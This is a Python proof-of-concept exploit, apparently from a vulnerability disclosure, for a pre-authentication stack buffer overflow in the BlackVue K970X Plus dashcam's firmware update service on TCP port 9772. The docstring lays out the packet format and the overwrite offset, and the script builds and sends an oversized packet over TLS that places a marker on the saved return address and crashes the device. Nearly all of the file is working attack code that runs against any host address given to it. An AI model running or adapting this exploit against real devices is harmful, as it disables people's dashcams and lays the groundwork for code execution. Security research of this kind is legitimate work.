#!/usr/bin/env python3
"""
BlackVue K970X Plus 1.003
Pre-authentication stack buffer overflow in the DMC rear-camera firmware
update service (TCP 9772, dmc_command_proc).

The service performs a TLS server handshake and then reads a 12-byte header:

    offset 0  u16  code
    offset 2  u16  (unused)
    offset 4  u16  version
    offset 6  u16  type      (big endian; 4 reaches the vulnerable branch)
    offset 8  u32  size      (big endian; used as the memcpy length)
    offset 12 12 bytes reserved
    offset 24 payload of `size` bytes

Only the size field matters.  With type=4 the application executes
    memcpy(stack_buffer, packet + 24, size)
without any bound; the saved return address is 422 bytes after the
destination, so a size of 512 or more corrupts the process stack.

Usage:
    python3 poc.py <dashcam-ip> [port]

Expected result: the connection is accepted, the packet is sent, and the
device's main application crashes (the hardware watchdog then reboots the
dashcam).  The PoC changes no configuration and leaves no file on the device.
"""
import socket
import ssl
import struct
import sys

TYPE_VULN = 4          # header type that reaches the vulnerable memcpy
SIZE_FIELD = 2048      # attacker controlled length (>= 512 corrupts the frame)
MARKER = 0x42424242    # lands on the saved return-address slot
MARKER_OFFSET = 422    # distance from the stack destination to saved LR


def build_packet(msg_type=TYPE_VULN, size=SIZE_FIELD, marker=MARKER):
    hdr = struct.pack('>HHH', 0x0001, 0x0000, 0x0000)
    hdr += struct.pack('>H', msg_type)
    hdr += struct.pack('>I', size)
    hdr += b'\x00' * 12
    payload = bytearray(b'A' * size)
    if size >= MARKER_OFFSET + 4:
        payload[MARKER_OFFSET:MARKER_OFFSET + 4] = struct.pack('<I', marker)
    return hdr + bytes(payload)


def send(host, port, packet):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    raw = socket.create_connection((host, port), timeout=10)
    try:
        tls = ctx.wrap_socket(raw, server_hostname=host)
    except ssl.SSLError as exc:
        print('[-] TLS handshake failed: %s' % exc)
        raw.close()
        return False
    print('[+] TLS handshake completed')
    tls.sendall(packet)
    print('[+] sent %d bytes (type=%d size=%d marker@%d=0x%08x)'
          % (len(packet), TYPE_VULN, SIZE_FIELD, MARKER_OFFSET, MARKER))
    try:
        data = tls.recv(64)
        print('[+] response: %r' % data)
    except Exception:
        print('[+] no response (connection reset after the copy)')
    finally:
        try:
            tls.close()
        except Exception:
            pass
    return True


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return 1
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 9772
    packet = build_packet()
    print('[*] target %s:%d' % (host, port))
    ok = send(host, port, packet)
    return 0 if ok else 2


if __name__ == '__main__':
    sys.exit(main())
